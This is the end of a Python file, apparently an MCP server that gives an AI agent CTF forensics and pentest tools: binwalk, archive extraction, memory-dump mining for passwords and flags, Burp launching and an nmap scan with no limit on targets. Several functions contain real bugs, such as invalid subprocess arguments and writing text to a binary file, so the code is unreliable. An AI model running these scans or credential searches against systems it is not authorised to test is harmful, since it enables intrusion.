def binwalk_scan(file_path: str) -> str:
    """Binwalk 扫描嵌入文件"""
    if not os.path.exists(file_path):
        return f"文件不存在: {file_path}"
    r = subprocess.run(["binwalk", file_path], capture_output=True, text=True, timeout=30)
    if r.returncode != 0:
        return f"binwalk 分析:\n{r.stdout}\n\n{r.stderr[:500]}"
    results = [f"Binwalk 分析:\n{r.stdout}"]
    # 自动提取
    tmp_dir = tempfile.mkdtemp(prefix="binwalk_")
    er = subprocess.run(["binwalk", "-eM", "-o", tmp_dir, file_path], capture_output=True, text=True, timeout=60, stderr=subprocess.DEVNULL)
    files = []
    for root, dirs, fnames in os.walk(tmp_dir):
        for fname in fnames:
            fp = os.path.join(root, fname)
            if os.path.getsize(fp) > 0:
                files.append(f"{os.path.getsize(fp):>10d}  {fp}")
    if files:
        results.append(f"\n提取文件:\n" + "\n".join(files[:20]))
    else:
        results.append(f"\n提取结果为空:\n{er.stderr[:500]}")
    shutil.rmtree(tmp_dir, ignore_errors=True)
    return "\n".join(results)

@mcp.tool()
def extract_archive(archive_path: str, password: str = "") -> str:
    """解压压缩包（ZIP/RAR/TAR.GZ/7Z）"""
    if not os.path.exists(archive_path):
        return f"文件不存在: {archive_path}"
    results = [f"解压: {archive_path} 密码: {password or '(无)'}\n"]
    tmp_dir = tempfile.mkdtemp(prefix="archive_")
    try:
        if archive_path.endswith(".zip"):
            args = ["unzip", "-o", archive_path, "-d", tmp_dir]
            if password:
                args.extend(["-P", password])
            proc = subprocess.run(args, capture_output=True, text=True, timeout=30)
            results.append(proc.stdout[:1000])
            results.append(proc.stderr[:500] if proc.returncode != 0 else "")
        elif archive_path.endswith((".tar.gz", ".tgz", ".tar")):
            proc = subprocess.run(["tar", "-xzf", archive_path, "-C", tmp_dir], capture_output=True, text=True, timeout=30)
            results.append(proc.stderr or "✅ 解压成功")
        elif archive_path.endswith(".gz"):
            out = os.path.join(tmp_dir, os.path.basename(archive_path[:-3]))
            proc = subprocess.run(["gunzip", "-c", archive_path], capture_output=True, text=True, timeout=30)
            with open(out, "wb") as f:
                f.write(proc.stdout)
            results.append(f"✅ 解压为: {out} ({len(proc.stdout)} bytes)")
        else:
            return f"不支持格式: {archive_path}"
        files = []
        for root, dirs, fnames in os.walk(tmp_dir):
            for fname in sorted(fnames):
                fp = os.path.join(root, fname)
                files.append(f"{os.path.getsize(fp):>10d}  {os.path.relpath(fp, tmp_dir)}")
        results.append(f"\n文件列表 ({len(files)} 个):\n" + "\n".join(files[:50]))
    except Exception as e:
        return f"解压错误: {e}"
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)
    return "\n".join(results)

@mcp.tool()
def analyze_memory_dump(dump_path: str) -> str:
    """分析内存镜像（strings 提取）"""
    if not os.path.exists(dump_path):
        return f"文件不存在: {dump_path}"
    results = []
    r = subprocess.run(["strings", "-n", "8", dump_path], capture_output=True, text=True, timeout=30)
    # 找敏感字符串
    creds = re.findall(r'(password|passwd|pwd)[\s:=]+[^\s]{3,50}', r.stdout, re.I)
    urls = re.findall(r'https?://[^\s"\'<]{5,80}', r.stdout)
    ips = re.findall(r'\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}', r.stdout)
    flags = re.findall(r'flag\{[^}]{3,80}\}', r.stdout, re.I)
    if flags:
        results.append(f"🔴 Flag 字符串:\n" + "\n".join(set(flags)))
    if creds:
        results.append(f"🔴 凭据:\n" + "\n".join(set(creds[:10])))
    if urls:
        results.append(f"URL ({len(set(urls))} 个):\n" + "\n".join(sorted(set(urls))[:10]))
    if ips:
        unique_ips = sorted(set(ip for ip in ips if not ip.startswith("0.") and not ip.startswith("127.")))
        results.append(f"IP 地址:\n" + "\n".join(unique_ips[:10]))
    return "\n".join(results) if results else f"strings样本:\n{r.stdout[:1000]}"

@mcp.tool()
def analyze_audio(audio_path: str) -> str:
    """分析音频文件（DTMF / 摩尔斯 / 频谱特征）"""
    if not os.path.exists(audio_path):
        return f"文件不存在: {audio_path}"
    results = []
    r = subprocess.run(["strings", "-n", "4", audio_path], capture_output=True, text=True, timeout=10)
    findings = []
    # DTMF
    if any(x in r.stdout for x in ["DTMF", "tone", "frequency"]):
        findings.append("包含 DTMF 音频")
    # Morse
    morse = re.findall(r'[-.]{2,}', r.stdout)
    if len(morse) > 3:
        findings.append(f"发现 {len(morse)} 处摩尔斯电码: {' '.join(morse[:10])}")
    # 文件元信息
    info = subprocess.run(["file", audio_path], capture_output=True, text=True).stdout
    results.append(f"文件: {info.strip()}")
    # strings
    results.append(f"\nstrings:\n{r.stdout[:1000]}")
    return "\n".join(results) if findings else "\n".join(results)

# ═══════════════════════════════════════════════════════════════
# Burp Suite 工具
# ═══════════════════════════════════════════════════════════════

@mcp.tool()
def open_burp(file_path: str = "") -> str:
    """打开 Burp Suite Professional"""
    burp_paths = [
        "/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub",
        "/Applications/Burp Suite Community.app/Contents/MacOS/JavaApplicationStub",
    ]
    for bp in burp_paths:
        if os.path.exists(bp):
            if file_path:
                subprocess.Popen([bp, "--project-file", file_path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            else:
                subprocess.Popen([bp], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return f"✅ Burp Suite 已启动: {bp}"
    return "⚠️ Burp Suite 未安装 (/Applications/Burp Suite*)"

# ═══════════════════════════════════════════════════════════════
# Nmap / 网络扫描
# ═══════════════════════════════════════════════════════════════

@mcp.tool()
def nmap_scan(target: str, ports: str = "1-1000", timing: str = "T4") -> str:
    """Nmap 端口扫描"""
    if not target:
        return "目标不能为空"
    result = subprocess.run(
        ["nmap", "-sV", "-sC", "-p", ports, f"-{timing}", target],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout[:3000] or result.stderr[:1000]

# ═══════════════════════════════════════════════════════════════
# 主入口
# ═══════════════════════════════════════════════════════════════

if __name__ == "__main__":
    print(f"CTF MCP Server 启动中...", file=sys.stderr)
    print(f"端点: http://localhost:8097  (或 stdio 模式)", file=sys.stderr)
    print(f"工具总数: {len(mcp._tool_manager._tools) if hasattr(mcp, '_tool_manager') else '?'}", file=sys.stderr)
    mcp.run()
